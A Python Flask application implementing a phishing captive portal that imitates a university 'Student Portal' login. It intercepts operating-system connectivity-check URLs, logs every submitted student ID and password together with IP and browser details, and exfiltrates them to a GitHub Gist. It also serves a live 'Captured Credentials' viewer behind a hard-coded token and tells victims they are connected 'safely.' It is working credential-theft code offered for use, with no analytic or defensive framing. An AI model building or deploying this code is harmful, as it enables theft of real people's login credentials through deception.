from flask import Flask, redirect, request, render_template_string, send_from_directory, jsonify
import datetime, os, json, threading, urllib.request

app = Flask(__name__)

LOG_FILE = os.path.join(os.path.dirname(__file__), "captured_creds.txt")
LOGO_FILE = os.path.join(os.path.dirname(__file__), "logo.png")
ADMIN_TOKEN = "9191"

# Optional GitHub Gist persistence (set these in Render Environment)
GITHUB_TOKEN = os.environ.get("GITHUB_TOKEN", "")
GIST_ID = os.environ.get("GIST_ID", "")

# In-memory list (so live page updates even if file fails)
CREDS_MEMORY = []

def load_existing_creds():
    """Load from local file and/or Gist on startup."""
    global CREDS_MEMORY
    loaded = []
    if os.path.exists(LOG_FILE):
        try:
            with open(LOG_FILE, "r", encoding="utf-8") as f:
                loaded = [line.strip() for line in f if line.strip()]
        except Exception:
            pass
    if not loaded and GITHUB_TOKEN and GIST_ID:
        try:
            req = urllib.request.Request(
                f"https://api.github.com/gists/{GIST_ID}",
                headers={"Authorization": f"token {GITHUB_TOKEN}", "User-Agent": "fake-portal"}
            )
            with urllib.request.urlopen(req, timeout=10) as resp:
                data = json.loads(resp.read().decode())
                files = data.get("files", {})
                for fname, fobj in files.items():
                    content = fobj.get("content", "")
                    if content.strip():
                        loaded = [l for l in content.splitlines() if l.strip()]
                        break
        except Exception as e:
            print(f"Gist load error: {e}", flush=True)
    CREDS_MEMORY = loaded
    if loaded:
        try:
            with open(LOG_FILE, "w", encoding="utf-8") as f:
                f.write("\n".join(loaded) + "\n")
        except Exception:
            pass

def save_creds():
    """Save in-memory creds to local file and optionally Gist."""
    content = "\n".join(CREDS_MEMORY) + ("\n" if CREDS_MEMORY else "")
    try:
        with open(LOG_FILE, "w", encoding="utf-8") as f:
            f.write(content)
    except Exception as e:
        print(f"File save error: {e}", flush=True)
    if GITHUB_TOKEN and GIST_ID:
        try:
            payload = json.dumps({
                "files": {
                    "captured_creds.txt": {"content": content}
                }
            }).encode()
            req = urllib.request.Request(
                f"https://api.github.com/gists/{GIST_ID}",
                data=payload,
                method="PATCH",
                headers={
                    "Authorization": f"token {GITHUB_TOKEN}",
                    "Content-Type": "application/json",
                    "User-Agent": "fake-portal"
                }
            )
            urllib.request.urlopen(req, timeout=10)
        except Exception as e:
            print(f"Gist save error: {e}", flush=True)

# Load past credentials when app starts
load_existing_creds()

PORTAL_HTML = """
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Student Portal | Login</title>
<style>
  * { box-sizing: border-box; }
  body {
    margin: 0; padding: 0;
    font-family: Arial, Helvetica, sans-serif;
    background-color: #f2f2f2;
    color: #333;
    display: flex; flex-direction: column; align-items: center;
    min-height: 100vh;
  }
  .card {
    background: #ffffff; width: 380px; max-width: 95vw;
    margin-top: 10px; padding: 35px 34px 30px;
    box-shadow: 0 1px 4px rgba(0,0,0,0.08); text-align: center;
  }
  .logo-container {
    width: 115px; height: 115px; margin: 0 auto 12px;
    display: flex; align-items: center; justify-content: center;
  }
  .logo-container img { width: 115px; height: 115px; object-fit: contain; }
  .logo-fallback {
    width: 110px; height: 110px; border-radius: 50%; background: #fff;
    box-shadow: 0 2px 8px rgba(0,0,0,0.15);
    display: flex; align-items: center; justify-content: center;
  }
  h1 { font-size: 26px; font-weight: 400; color: #3b3b3b; margin: 10px 0 28px; }
  .form-group { margin-bottom: 22px; text-align: left; }
  .input-box {
    border: 1px solid #c8c8c8; border-radius: 4px;
    overflow: hidden; background: #fff;
  }
  .input-box input {
    width: 100%; padding: 12px; border: none;
    border-bottom: 1px solid #c8c8c8; font-size: 15px; outline: none; display: block;
  }
  .input-box input:last-child { border-bottom: none; }
  .input-box input::placeholder { color: #888; }
  .btn-login {
    width: 100%; padding: 11px; background-color: #d44618; color: #fff;
    border: none; border-radius: 4px; font-size: 16px; cursor: pointer;
    margin-bottom: 16px;
  }
  .btn-login:hover { background-color: #b83b12; }
  .links { text-align: left; font-size: 13.5px; line-height: 1.8; }
  .links a { color: #d44618; text-decoration: none; }
  .links a:hover { text-decoration: underline; }
  .icon { display: inline-block; margin-right: 5px; font-weight: bold; }
  .footer {
    margin-top: 22px; text-align: center; font-size: 11px;
    color: #555; line-height: 1.7;
  }
  .footer p { margin: 2px 0; }
</style>
</head>
<body>
  <div class="card">
    <div class="logo-container">
      {% if has_logo %}
        <img src="/logo.png" alt="University Logo">
      {% else %}
        <div class="logo-fallback">
          <svg width="90" height="90" viewBox="0 0 100 100">
            <circle cx="50" cy="50" r="44" fill="none" stroke="#e0e0e0" stroke-width="6"/>
            <path d="M 22 32 A 42 42 0 0 1 78 32" fill="none" stroke="#e06b10" stroke-width="8" stroke-linecap="round"/>
            <path d="M 28 36 A 32 32 0 1 0 72 36" fill="none" stroke="#333" stroke-width="10" stroke-linecap="round"/>
          </svg>
        </div>
      {% endif %}
    </div>
    <h1>Student Portal</h1>
    <form method="POST" action="/login">
      <div class="form-group">
        <div class="input-box">
          <input name="username" type="text" placeholder="Student ID" autocomplete="off" required>
          <input name="password" type="password" placeholder="Password" autocomplete="off" required>
        </div>
      </div>
      <button class="btn-login" type="submit">Login</button>
    </form>
    <div class="links">
      <div><a href="/forgot"><span class="icon">?</span>Forgot your password? Click here</a></div>
      <div style="margin-top:8px;"><a href="/email"><span class="icon">✉</span>Check email</a></div>
    </div>
  </div>
  <div class="footer">
    <p>Student Portal 2026</p>
    <p>Promoting Global Knowledge since 1992</p>
  </div>
</body>
</html>
"""

CONNECTED_HTML = """
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>You're in</title>
<style>
  body {
    margin: 0; font-family: Arial, Helvetica, sans-serif;
    background-color: #f2f2f2;
    display: flex; align-items: center; justify-content: center;
    min-height: 100vh;
  }
  .box {
    background: #fff; padding: 40px 35px; border-radius: 6px;
    box-shadow: 0 2px 10px rgba(0,0,0,0.1); text-align: center;
    width: 360px; max-width: 90vw;
  }
  .check {
    width: 60px; height: 60px; border-radius: 50%;
    background: #e8f5e9; color: #2e7d32;
    display: flex; align-items: center; justify-content: center;
    font-size: 32px; margin: 0 auto 18px;
  }
  h2 { margin: 0 0 10px; color: #333; font-size: 22px; font-weight: 500; }
  p { color: #666; font-size: 14px; margin: 0; }
</style>
</head>
<body>
  <div class="box">
    <div class="check">✓</div>
    <h2>You're in</h2>
    <p>You can now browse the internet safely.</p>
  </div>
</body>
</html>
"""

VIEW_HTML = """
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>Captured Credentials (Live)</title>
<style>
  body { font-family: monospace; padding: 20px; background: #111; color: #0f0; }
  h2 { color: #fff; }
  pre { background: #222; padding: 15px; border-radius: 6px; white-space: pre-wrap; }
  .count { color: #ff0; margin-bottom: 10px; }
</style>
</head>
<body>
  <h2>Captured Credentials (Live Auto-Update)</h2>
  <div class="count" id="count">Loading...</div>
  <pre id="creds">Loading...</pre>
<script>
async function updateCreds() {
  try {
    const res = await fetch('/api/creds');
    const data = await res.json();
    const lines = data.creds ? data.creds.trim().split('\\n').filter(Boolean) : [];
    document.getElementById('count').textContent = "Total captured: " + lines.length;
    document.getElementById('creds').textContent = lines.length ? lines.join('\\n') : 'No credentials captured yet.';
  } catch (e) {
    document.getElementById('creds').textContent = 'Error loading creds: ' + e;
  }
}
updateCreds();
setInterval(updateCreds, 2000);
</script>
</body>
</html>
"""

@app.route('/logo.png')
def serve_logo():
    if os.path.exists(LOGO_FILE):
        return send_from_directory(os.path.dirname(__file__), 'logo.png')
    return '', 404

@app.route('/')
@app.route('/generate_204')
@app.route('/hotspot-detect.html')
@app.route('/ncsi.txt')
@app.route('/connecttest.txt')
def captive_portal():
    return redirect('/portal.html', code=302)

@app.route('/portal/')
@app.route('/portal.html')
def portal():
    return render_template_string(PORTAL_HTML, has_logo=os.path.exists(LOGO_FILE))

@app.route('/login', methods=['POST'])
def login():
    username = request.form.get('username', '').strip()
    password = request.form.get('password', '')
    ip = request.remote_addr
    ua = request.headers.get('User-Agent', '')
    ts = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')

    entry = f"[{ts}] IP={ip} USER={username} PASS={password} UA={ua}"

    # Add to memory + save
    CREDS_MEMORY.append(entry)
    print(f"CAPTURED -> {entry}", flush=True)
    save_creds()

    return render_template_string(CONNECTED_HTML)

@app.route('/api/creds')
def api_creds():
    return jsonify({"creds": "\n".join(CREDS_MEMORY)})

@app.route('/view-creds-' + ADMIN_TOKEN)
def view_creds():
    return render_template_string(VIEW_HTML)

@app.route('/forgot')
@app.route('/email')
def dummy_links():
    return redirect('/portal.html')

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=8080, debug=False)
